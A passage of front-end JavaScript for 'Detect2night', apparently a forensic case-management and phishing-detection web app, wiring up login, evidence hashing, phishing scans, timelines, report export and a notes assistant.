      showLanding();
      notify(mode === "signup" ? "Account created and signed in." : "Signed in successfully.");
    } catch (error) {
      errorBox.textContent = error.message || "Authentication failed.";
    } finally { submit.disabled = false; }
  }

  /* Landing Portal */
  function renderLandingSnapshot() {
    const leadCase = appState.cases.find((c) => c.id === appState.activeCaseId) || appState.cases[0];
    const verified = appState.evidence.filter((e) => e.verification === "VERIFIED").length;
    const ratio = appState.evidence.length ? Math.round((verified / appState.evidence.length) * 1000) / 10 : 100;
    const alerts = appState.threats.filter((t) => t.status !== "Acknowledged").length;

    if (leadCase) {
      document.getElementById("landing-case-id").textContent = "Lead Case · " + leadCase.id;
      document.getElementById("landing-case-title").textContent = leadCase.title;
      document.getElementById("landing-case-notes").textContent = leadCase.notes;
    }
    document.getElementById("landing-stat-verified").textContent = ratio + "%";
    document.getElementById("landing-stat-evidence").textContent = String(appState.evidence.length);
    document.getElementById("landing-stat-alerts").textContent = String(alerts).padStart(2, "0");
    document.getElementById("landing-analyst-input").value = appState.analyst || "Elena Vance · Lead DFIR Analyst";
  }

  async function enterWorkspace(targetView) {
    if (!authenticatedUser) { showLogin("Please sign in first."); return; }
    const inp = document.getElementById("landing-analyst-input");
    if (inp && inp.value.trim() && inp.value.trim() !== appState.analyst) {
      appState.analyst = inp.value.trim();
      await persist();
    }
    document.getElementById("landing-view").classList.add("is-hidden");
    document.getElementById("app-shell").classList.remove("is-hidden");
    navigateTo(targetView);
  }

  /* Event Bindings */
  function setupEvents() {
    const authForm = document.getElementById("login-form");
    authForm.addEventListener("submit", (event) => { event.preventDefault(); authenticate("signin"); });
    document.getElementById("signup-btn").addEventListener("click", () => authenticate("signup"));
    document.getElementById("login-back-btn").addEventListener("click", () => showLogin("Sign in to continue."));
    document.getElementById("use-demo-login").addEventListener("click", async () => {
      if (window.Detect2nightAuth && window.Detect2nightAuth.configured) return;
      resetSessionUi();
      authenticatedUser = { id: "offline-demo" };
      appState = await window.JsonStorage.init();
      loadUserNotes();
      showLanding();
    });
    document.getElementById("logout-btn").addEventListener("click", async () => {
      await window.JsonStorage.flush();
      if (window.JsonStorage.hasUnsyncedChanges() && !confirm("Your latest changes could not be saved to the cloud. Sign out anyway?")) return;
      try { if (window.Detect2nightAuth && window.Detect2nightAuth.configured) await window.Detect2nightAuth.signOut(); }
      catch (error) { notify("Sign out failed: " + error.message); return; }
      authenticatedUser = null;
      window.JsonStorage.clearSession();
      appState = window.JsonStorage.blank();
      resetSessionUi();
      updateSidebarState();
      showLogin("You have signed out.");
    });
    if (window.Detect2nightAuth && window.Detect2nightAuth.configured) {
      document.getElementById("demo-credentials").classList.add("is-hidden");
      document.getElementById("login-footnote").textContent = "Use your Supabase account. New accounts may require email confirmation.";
    } else {
      document.getElementById("login-footnote").textContent = "Supabase is not configured; offline demo mode is available.";
    }
    const brightness = document.getElementById("lamp-brightness");
    if (brightness) {
      const saved = localStorage.getItem("detect2night-lamp-brightness") || "75";
      brightness.value = saved;
      document.documentElement.style.setProperty("--lamp-brightness", String(Number(saved) / 100));
      const brightnessOutput = document.getElementById("lamp-brightness-value");
      if (brightnessOutput) brightnessOutput.textContent = `${saved}%`;
      brightness.addEventListener("input", () => {
        const value = Number(brightness.value);
        document.documentElement.style.setProperty("--lamp-brightness", String(value / 100));
        if (brightnessOutput) brightnessOutput.textContent = `${value}%`;
        localStorage.setItem("detect2night-lamp-brightness", String(value));
      });
    }
    // Universal tactile click feedback across the interface.
    document.addEventListener("click", (event) => {
      const target = event.target.closest("button, .nav-item, .case-card, .evidence-card, .panel-header");
      if (!target) return;
      target.classList.remove("ui-clicked");
      void target.offsetWidth;
      target.classList.add("ui-clicked");
      window.setTimeout(() => target.classList.remove("ui-clicked"), 420);
    });
    // Landing Portal
    document.getElementById("enter-dashboard-btn").addEventListener("click", () => enterWorkspace("dashboard"));
    document.getElementById("landing-quick-lab-btn").addEventListener("click", () => enterWorkspace("cases"));
    document.getElementById("landing-quick-phish-btn").addEventListener("click", () => enterWorkspace("phishing"));
    document.getElementById("back-landing-btn").addEventListener("click", () => {
      setMenuOpen(false);
      document.getElementById("app-shell").classList.add("is-hidden");
      document.getElementById("ai-robot-widget").classList.add("is-visible");
      renderLandingSnapshot();
      document.getElementById("landing-view").classList.remove("is-hidden");
    });

    // Menu Drawer Button
    document.getElementById("menu-toggle-btn").addEventListener("click", () => {
      const open = !document.getElementById("nav-drawer").classList.contains("open");
      setMenuOpen(open);
    });
    document.getElementById("close-menu-btn").addEventListener("click", () => setMenuOpen(false));
    document.getElementById("menu-backdrop").addEventListener("click", () => setMenuOpen(false));

    document.querySelectorAll(".nav-item").forEach((btn) => {
      btn.addEventListener("click", () => navigateTo(btn.dataset.view));
    });
    document.querySelectorAll("[data-jump]").forEach((btn) => {
      btn.addEventListener("click", () => navigateTo(btn.dataset.jump));
    });

    // Clicking the Case Records Overview opens a centered on-screen popup.
    document.querySelectorAll("[data-open-cases]").forEach((panel) => {
      const openCases = (event) => {
        if (event.target.closest("button")) return;
        openCaseRecordsPopup();
      };
      panel.addEventListener("click", openCases);
      panel.addEventListener("keydown", (event) => {
        if (event.key === "Enter" || event.key === " ") {
          event.preventDefault();
          openCaseRecordsPopup();
        }
      });
    });
    document.querySelectorAll("[data-open-cases-popup]").forEach((button) => {
      button.addEventListener("click", openCaseRecordsPopup);
    });

    document.getElementById("active-case-select").addEventListener("change", async (e) => {
      appState.activeCaseId = e.target.value;
      selectedEvidenceId = null;
      await persist();
      refreshView(currentView);
      notify("Scope: " + (appState.activeCaseId === "ALL" ? "All Cases" : appState.activeCaseId));
    });

    // Global Search
    const gSearch = document.getElementById("global-search");
    gSearch.addEventListener("keydown", (e) => {
      if (e.key !== "Enter") return;
      const val = gSearch.value.trim();
      if (!val) return;
      if (/^https?:\/\//i.test(val)) {
        navigateTo("phishing");
        document.getElementById("phish-url-input").value = val;
        recordPhishScan(analyzeUrlPhishing(val));
      } else if (/^BDF-\d+/i.test(val)) {
        navigateTo("cases");
        document.getElementById("case-search").value = val;
        renderCasesAndLab();
      } else {
        navigateTo("timeline");
        document.getElementById("timeline-search").value = val;
        renderTimelineList();
      }
    });

    document.addEventListener("keydown", (e) => {
      if (e.key === "/" && !["INPUT", "TEXTAREA", "SELECT"].includes(document.activeElement.tagName)) {
        e.preventDefault();
        gSearch.focus();
      } else if (e.key === "Escape") {
        document.getElementById("modal-backdrop").classList.add("is-hidden");
        setMenuOpen(false);
      }
    });

    // JSON Storage Controls
    document.getElementById("export-store-json-btn").addEventListener("click", () => {
      window.JsonStorage.exportJson(appState, "detect2night-store.json");
      notify("Exported JSON storage module.");
    });

    const importInp = document.getElementById("import-json-input");
    document.getElementById("import-store-json-btn").addEventListener("click", () => importInp.click());
    importInp.addEventListener("change", async (e) => {
      const file = e.target.files && e.target.files[0];
      if (!file) return;
      try {
        appState = await window.JsonStorage.importJson(file);
        persist();
        selectedEvidenceId = null;
        latestPhishScan = null;
        chatLog = [];
        refreshView(currentView);
        notify("Imported JSON store successfully.");
      } catch (err) {
        notify(err.message || "Invalid JSON file.");
      } finally {
        importInp.value = "";
      }
    });

    document.getElementById("reset-demo-btn").addEventListener("click", async () => {
      appState = await window.JsonStorage.reset();
      persist();
      selectedEvidenceId = null;
      latestPhishScan = null;
      chatLog = [];
      clearStagedEvidence();
      refreshView(currentView);
      notify("Sample JSON data restored.");
    });

    // Case Record Management + Linear Evidence Lab
    document.getElementById("toggle-case-form-btn").addEventListener("click", () => {
      const form = document.getElementById("create-case-form");
      form.classList.toggle("is-hidden");
      if (!form.classList.contains("is-hidden")) rollNextCaseId();
    });
    document.getElementById("cancel-case-form-btn").addEventListener("click", () => {
      document.getElementById("create-case-form").classList.add("is-hidden");
    });
    document.getElementById("suggest-case-id-btn").addEventListener("click", rollNextCaseId);
    document.getElementById("create-case-form").addEventListener("submit", submitNewCase);

    ["case-search", "case-filter-status", "case-filter-priority"].forEach((id) => {
      document.getElementById(id).addEventListener("input", renderCasesAndLab);
      document.getElementById(id).addEventListener("change", renderCasesAndLab);
    });

    document.getElementById("cases-list").addEventListener("click", async (e) => {
      const stepBtn = e.target.closest("[data-case-step]");
      if (stepBtn) {
        e.stopPropagation();
        const c = appState.cases.find((x) => x.id === stepBtn.dataset.caseStep);
        if (!c) return;
        const seq = ["Open", "In Progress", "Under Review", "Closed"];
        const nxt = seq[(seq.indexOf(c.status) + 1) % seq.length];
        c.status = nxt;
        c.progress = nxt === "Closed" ? 100 : nxt === "Under Review" ? 85 : nxt === "In Progress" ? 55 : 20;
        await persist();
        renderCasesAndLab();
        notify(c.id + " → " + nxt);
        return;
      }

      const card = e.target.closest("[data-select-case]");
      if (card) {
        appState.activeCaseId = card.dataset.selectCase;
        selectedEvidenceId = null;
        await persist();
        updateSidebarState();
        renderCasesAndLab();
        const selectedCase = appState.cases.find((item) => item.id === card.dataset.selectCase);
        if (selectedCase) openCaseReport(selectedCase);
      }
    });

    document.getElementById("ev-prev-btn").addEventListener("click", () => stepLinearEvidence(-1));
    document.getElementById("ev-next-btn").addEventListener("click", () => stepLinearEvidence(1));
    document.getElementById("ev-plus-top-btn").addEventListener("click", () => toggleAddDrawer(true));
    document.getElementById("ev-add-close-btn").addEventListener("click", () => toggleAddDrawer(false));

    document.getElementById("linear-evidence-track").addEventListener("click", (e) => {
      const node = e.target.closest("[data-ev-select]");
      if (!node) return;
      selectedEvidenceId = node.dataset.evSelect;
      renderLinearEvidenceLab(getTargetCaseId());
      const record = (appState.evidence || []).find(item => item.id === node.dataset.evSelect);
      if (record) openEvidenceRecord(record);
    });

    document.getElementById("ev-detail-card").addEventListener("click", (e) => {
      const copyBtn = e.target.closest("[data-ev-copy]");
      if (copyBtn) {
        if (navigator.clipboard) navigator.clipboard.writeText(copyBtn.dataset.evCopy).catch(() => {});
        notify("SHA-256 hash copied.");
        return;
      }
      const verifyBtn = e.target.closest("[data-ev-verify]");
      if (verifyBtn) {
        verifyEvidenceHash(verifyBtn.dataset.evVerify);
        return;
      }
      const logBtn = e.target.closest("[data-ev-log]");
      if (logBtn) showCustodyDialog(logBtn.dataset.evLog);
    });

    const fileInp = document.getElementById("evidence-file-input");
    const drop = document.getElementById("drop-zone");
    document.getElementById("browse-evidence-btn").addEventListener("click", (e) => {
      e.stopPropagation();
      fileInp.click();
    });
    drop.addEventListener("click", (e) => {
      if (!e.target.closest("[data-sample]")) fileInp.click();
    });
    drop.addEventListener("dragover", (e) => {
      e.preventDefault();
      drop.classList.add("drag-over");
    });
    drop.addEventListener("dragleave", () => drop.classList.remove("drag-over"));
    drop.addEventListener("drop", (e) => {
      e.preventDefault();
      drop.classList.remove("drag-over");
      if (e.dataTransfer.files && e.dataTransfer.files[0]) stageEvidenceItem(e.dataTransfer.files[0]);
    });
    fileInp.addEventListener("change", (e) => {
      if (e.target.files && e.target.files[0]) stageEvidenceItem(e.target.files[0]);
    });
    document.querySelectorAll("[data-sample]").forEach((chip) => {
      chip.addEventListener("click", (e) => {
        e.stopPropagation();
        const sample = appState.sampleFiles && appState.sampleFiles[chip.dataset.sample];
        if (sample) stageEvidenceItem(sample, sample.demoText);
      });
    });
    document.getElementById("commit-evidence-btn").addEventListener("click", commitStagedEvidence);
    document.getElementById("cancel-stage-btn").addEventListener("click", clearStagedEvidence);

    // Phishing File or Link Detector
    document.getElementById("phish-url-form").addEventListener("submit", async (e) => {
      e.preventDefault();
      const val = document.getElementById("phish-url-input").value.trim();
      if (!val) return;
      await recordPhishScan(analyzeUrlPhishing(val));
    });

    document.querySelectorAll("[data-url-sample]").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const url = PHISH_LINK_SAMPLES[btn.dataset.urlSample];
        if (!url) return;
        document.getElementById("phish-url-input").value = url;
        await recordPhishScan(analyzeUrlPhishing(url));
      });
    });

    const phishFileInp = document.getElementById("phish-file-input");
    const phishDrop = document.getElementById("phish-file-drop");
    document.getElementById("phish-browse-btn").addEventListener("click", (e) => {
      e.stopPropagation();
      phishFileInp.click();
    });
    phishDrop.addEventListener("click", (e) => {
      if (!e.target.closest("[data-file-sample]")) phishFileInp.click();
    });
    phishDrop.addEventListener("dragover", (e) => {
      e.preventDefault();
      phishDrop.classList.add("drag-over");
    });
    phishDrop.addEventListener("dragleave", () => phishDrop.classList.remove("drag-over"));
    phishDrop.addEventListener("drop", async (e) => {
      e.preventDefault();
      phishDrop.classList.remove("drag-over");
      const file = e.dataTransfer.files && e.dataTransfer.files[0];
      if (file) {
        const slice = file.size > 512 * 1024 ? file.slice(0, 512 * 1024) : file;
        await recordPhishScan(await analyzeFilePhishing(file.name, file.size, await slice.arrayBuffer()));
      }
    });
    phishFileInp.addEventListener("change", async (e) => {
      const file = e.target.files && e.target.files[0];
      if (file) {
        const slice = file.size > 512 * 1024 ? file.slice(0, 512 * 1024) : file;
        await recordPhishScan(await analyzeFilePhishing(file.name, file.size, await slice.arrayBuffer()));
        phishFileInp.value = "";
      }
    });
    document.querySelectorAll("[data-file-sample]").forEach((btn) => {
      btn.addEventListener("click", async (e) => {
        e.stopPropagation();
        const sample = PHISH_FILE_SAMPLES[btn.dataset.fileSample];
        if (!sample) return;
        await recordPhishScan(await analyzeFilePhishing(sample.name, sample.bytes.byteLength, sample.bytes.buffer));
      });
    });

    document.getElementById("phish-filter-verdict").addEventListener("change", renderPhishingDetector);
    document.getElementById("phish-clear-history-btn").addEventListener("click", async () => {
      appState.phishingScans = [];
      latestPhishScan = null;
      await persist();
      updateSidebarState();
      renderPhishingDetector();
      notify("Phishing scan history cleared.");
    });
    document.getElementById("phish-history-tbody").addEventListener("click", (e) => {
      const btn = e.target.closest("[data-phish-view]");
      if (!btn) return;
      const found = (appState.phishingScans || []).find((s) => s.id === btn.dataset.phishView);
      if (found) {
        latestPhishScan = found;
        renderPhishingDetector();
        const explanation = found.verdict === "SAFE"
          ? "No covered risk indicators were found by the local checks. This is not a guarantee that the destination or file is harmless."
          : found.verdict === "DANGEROUS"
            ? "Multiple high-risk indicators were detected. Do not open the item. Preserve it as evidence and investigate its origin."
            : "Potentially suspicious indicators were detected. Do not enter credentials or open attachments until independently verified.";
        const details = found.meta || {};
        const findings = Array.isArray(found.reasons) ? found.reasons.filter(Boolean) : [];
        const reportHtml = `<div class="phish-report-head"><span class="pill ${badgeClass(found.verdict)}">${sanitize(found.verdict)} · ${sanitize(found.score)}/100</span><p>${sanitize(explanation)}</p></div><h3>Inspection report</h3><div class="kv-box"><span>INSPECTED ITEM</span><strong style="word-break:break-all">${sanitize(found.target || "Unknown item")}</strong></div><div class="kv-box"><span>TYPE / SCAN ID</span><strong>${sanitize(found.kind || "Unknown")} · ${sanitize(found.id || "N/A")}</strong></div><div class="kv-box"><span>SCANNED</span><strong>${sanitize(found.scannedAt ? formatTime(found.scannedAt) : "Time not recorded")}</strong></div><h3>Why this risk level?</h3>${findings.length ? `<ul class="verdict-reasons">${findings.map(r => `<li>${sanitize(r)}</li>`).join("")}</ul>` : "<p>No detailed indicators were stored for this scan.</p>"}<h3>Technical details</h3><div class="kv-box"><span>HOST / FILE SIZE</span><strong>${sanitize(details.host || details.size || "Not available")}</strong></div><div class="kv-box"><span>PROTOCOL / SIGNATURE</span><strong>${sanitize(details.protocol || details.magic || "Not available")}</strong></div><h3>Recommended action</h3><p>${found.verdict === "SAFE" ? "Continue with normal caution. Verify the sender and context before trusting links or files." : found.verdict === "DANGEROUS" ? "Do not open or execute. Isolate the file or block the URL, preserve a copy for evidence, and escalate for review." : "Avoid interacting with it. Verify through the official website or a known contact, then rescan if new evidence becomes available."}</p><p class="form-hint">Local heuristic report only; it does not query live threat-intelligence or reputation services.</p><div class="case-report-actions no-print"><button class="btn btn-primary" type="button" data-print-modal-report>Print inspection report / Save as PDF</button><button class="btn btn-secondary" type="button" data-share-modal-report>Share inspection report</button></div>`;
        showModalWithData("PHISHING INSPECTION · " + found.verdict, "Scan report · " + (found.id || "Record"), reportHtml);
      }
    });

    // Timeline
    ["timeline-search", "timeline-category", "timeline-date", "timeline-sort"].forEach((id) => {
      document.getElementById(id).addEventListener("input", renderTimelineList);
      document.getElementById(id).addEventListener("change", renderTimelineList);
    });
    document.getElementById("timeline-reset-btn").addEventListener("click", () => {
      document.getElementById("timeline-search").value = "";
      document.getElementById("timeline-category").value = "all";
      document.getElementById("timeline-date").value = "";
      renderTimelineList();
    });

    // Reports
    ["report-case-select", "rep-inc-ev", "rep-inc-th", "rep-inc-tl"].forEach((id) => {
      document.getElementById(id).addEventListener("change", renderShortReport);
    });
    document.getElementById("generate-report-btn").addEventListener("click", () => {
      renderShortReport();
      notify("Short forensic report updated.");
    });
    document.getElementById("print-report-btn").addEventListener("click", () => window.print());
    document.getElementById("export-json-btn").addEventListener("click", () => {
      const rep = getShortReportData();
      downloadFile(rep.caseObj.id + "-short-report.json", JSON.stringify(rep, null, 2), "application/json");
      notify("Exported short report JSON.");
    });
    document.getElementById("export-md-btn").addEventListener("click", () => {
      const rep = getShortReportData();
      const md = [
        `# Detect2night Short Forensic Report — ${rep.caseObj.id}`,
        `**Title:** ${rep.caseObj.title}`,
        `**Lead:** ${rep.caseObj.investigator} | **Priority:** ${rep.caseObj.priority} | **Status:** ${rep.caseObj.status}`,
        `**Generated:** ${rep.generatedAt}`,
        `\n## Conclusion\n${rep.notes}`,
        rep.evidence.length ? `\n## Evidence (${rep.evidence.length})\n` + rep.evidence.map((e) => `- **${e.id}** \`${e.name}\` | \`${e.sha256}\` (${e.verification})`).join("\n") : "",
        rep.findings.length ? `\n## Top Findings\n` + rep.findings.map((f) => `- **[${f.severity}]** ${f.title}`).join("\n") : "",
        rep.timeline.length ? `\n## Key Timeline\n` + rep.timeline.map((t) => `- \`${t.displayTime}\` ${t.title}`).join("\n") : ""
      ].filter(Boolean).join("\n");
      downloadFile(rep.caseObj.id + "-short-report.md", md, "text/markdown");
      notify("Exported short report Markdown.");
    });

    // Floating AI Robot Widget
    const robotToggle = document.getElementById("ai-robot-toggle");
    const robotPanel = document.getElementById("ai-robot-panel");
    const toggleRobotChat = (open) => {
      const next = typeof open === "boolean" ? open : robotPanel.classList.contains("is-hidden");
      robotPanel.classList.toggle("is-hidden", !next);
      robotToggle.setAttribute("aria-expanded", String(next));
      if (next) { renderAiFeed(); setAssistantTab("notes"); }
    };
    const setAssistantTab = (tab) => {
      const notesOn = tab === "notes";
      document.getElementById("assistant-notes-view").classList.toggle("is-hidden", !notesOn);
      document.getElementById("assistant-chat-view").classList.toggle("is-hidden", notesOn);
      document.getElementById("assistant-notes-tab").classList.toggle("active", notesOn);
      document.getElementById("assistant-chat-tab").classList.toggle("active", !notesOn);
      document.getElementById("assistant-notes-tab").setAttribute("aria-selected", String(notesOn));
      document.getElementById("assistant-chat-tab").setAttribute("aria-selected", String(!notesOn));
    };
    document.getElementById("assistant-notes-tab").addEventListener("click", () => setAssistantTab("notes"));
    document.getElementById("assistant-chat-tab").addEventListener("click", () => { setAssistantTab("chat"); renderAiFeed(); });
    robotToggle.addEventListener("click", () => {
      robotToggle.classList.remove("reactor-fire");
      void robotToggle.offsetWidth;
      robotToggle.classList.add("reactor-fire");
      toggleRobotChat();
      window.setTimeout(() => robotToggle.classList.remove("reactor-fire"), 700);
    });
    document.getElementById("ai-robot-close").addEventListener("click", () => toggleRobotChat(false));
    document.getElementById("ai-clear-chat").addEventListener("click", () => {
      chatLog = [];
      populateAiScope();
    });
    document.querySelectorAll(".prompt-chip").forEach((chip) => {
      chip.addEventListener("click", () => {
        if (chip.dataset.jump) { if (chip.dataset.jump === "notes") { toggleRobotChat(true); setAssistantTab("notes"); } else navigateTo(chip.dataset.jump); return; }
        sendAiMessage(chip.dataset.prompt);
      });
    });
    const assistantNotes = document.getElementById("assistant-notes-editor");
    if (assistantNotes) {
      assistantNotes.addEventListener("input", () => {
        localStorage.setItem(userKey(NOTES_KEY), assistantNotes.value);
        const status = document.getElementById("assistant-note-save-state");
        if (status) status.textContent = "Saved just now";
        const legacy = document.getElementById("notes-editor"); if (legacy) legacy.value = assistantNotes.value;
      });
      const photoBox = document.getElementById("assistant-note-photos");
      document.getElementById("assistant-note-photo").addEventListener("change", async (event) => {
        const files = Array.from(event.target.files || []).filter(f => f.type.startsWith("image/"));
        for (const file of files) {
          const dataUrl = await new Promise(resolve => { const reader = new FileReader(); reader.onload = () => resolve(reader.result); reader.readAsDataURL(file); });
          const img = new Image(); img.src = dataUrl;
          await new Promise(resolve => { img.onload = resolve; img.onerror = resolve; });
          if (!img.naturalWidth) continue;
          const scale = Math.min(1, 1280 / Math.max(img.naturalWidth, img.naturalHeight));
          const canvas = document.createElement("canvas"); canvas.width = Math.round(img.naturalWidth * scale); canvas.height = Math.round(img.naturalHeight * scale);
          canvas.getContext("2d").drawImage(img, 0, 0, canvas.width, canvas.height);
          notePhotos.push(canvas.toDataURL("image/jpeg", 0.72));
        }
        try { localStorage.setItem(userKey(PHOTOS_KEY), JSON.stringify(notePhotos)); drawNotePhotos(); document.getElementById("assistant-note-save-state").textContent = "Notes & photos saved"; }
        catch (_) { notify("Photo storage is full. Remove an older photo and try again."); }
        event.target.value = "";
      });
      photoBox.addEventListener("click", (event) => {
        const remove = event.target.closest("[data-remove-note-photo]"); if (!remove) return;
        notePhotos.splice(Number(remove.dataset.removeNotePhoto), 1); localStorage.setItem(userKey(PHOTOS_KEY), JSON.stringify(notePhotos)); drawNotePhotos();
      });
      document.getElementById("assistant-note-download").addEventListener("click", () => downloadFile("detect2night-investigation-notes.txt", assistantNotes.value, "text/plain"));
    }

    const notesEditor = document.getElementById("notes-editor");
    if (notesEditor) notesEditor.addEventListener("input", () => {
      localStorage.setItem(userKey(NOTES_KEY), notesEditor.value);
      const state = document.getElementById("notes-save-state");
      if (state) state.textContent = "Saved on this device";
    });
    document.getElementById("notes-download-btn")?.addEventListener("click", () => downloadFile("detect2night-notes.txt", notesEditor.value, "text/plain"));
    document.getElementById("notes-clear-btn")?.addEventListener("click", () => {
      if (!confirm("Clear all saved notes on this device?")) return;
      notesEditor.value = ""; localStorage.removeItem(userKey(NOTES_KEY));
      document.getElementById("notes-save-state").textContent = "Notes cleared";
    });
    document.getElementById("ai-chat-form").addEventListener("submit", (e) => {
      e.preventDefault();
      const inp = document.getElementById("ai-input");
      const val = inp.value;
      inp.value = "";
      sendAiMessage(val);
    });

    // Modal
    document.getElementById("modal-body").addEventListener("click", (event) => {
      const caseButton = event.target.closest("[data-popup-case]");
      if (caseButton) {
        const found = appState.cases.find((c) => c.id === caseButton.dataset.popupCase);
        if (found) openCaseReport(found);
      }
      if (event.target.closest("[data-print-case-report], [data-print-modal-report]")) printModalReport();
      if (event.target.closest("[data-share-modal-report]")) shareModalReport();
    });
    document.getElementById("modal-close-btn").addEventListener("click", () => {
      document.getElementById("modal-backdrop").classList.add("is-hidden");
    });
    document.getElementById("modal-backdrop").addEventListener("click", (e) => {
      if (e.target.id === "modal-backdrop") {
        document.getElementById("modal-backdrop").classList.add("is-hidden");
      }
    });
  }

  async function init() {
    setupEvents();
    try {
      const cloudMode = Boolean(window.Detect2nightAuth && window.Detect2nightAuth.configured);
      const session = cloudMode ? await window.Detect2nightAuth.getSession() : null;
      if (session && session.user) {
        const nextState = await window.JsonStorage.initForUser(session.user.id);
        authenticatedUser = session.user;
        appState = nextState;
        loadUserNotes();
        showLanding();
      } else {
        appState = cloudMode ? window.JsonStorage.blank() : await window.JsonStorage.init();
        showLogin("");
      }
    } catch (error) {
      console.error("Detect2night startup:", error);
      authenticatedUser = null;
      window.JsonStorage.clearSession();
      appState = window.JsonStorage.blank();
      showLogin("Could not load your cloud data: " + error.message);
    }
    rollNextCaseId();
    updateSidebarState();
    updateStorageBadge();
  }

  init();
})();
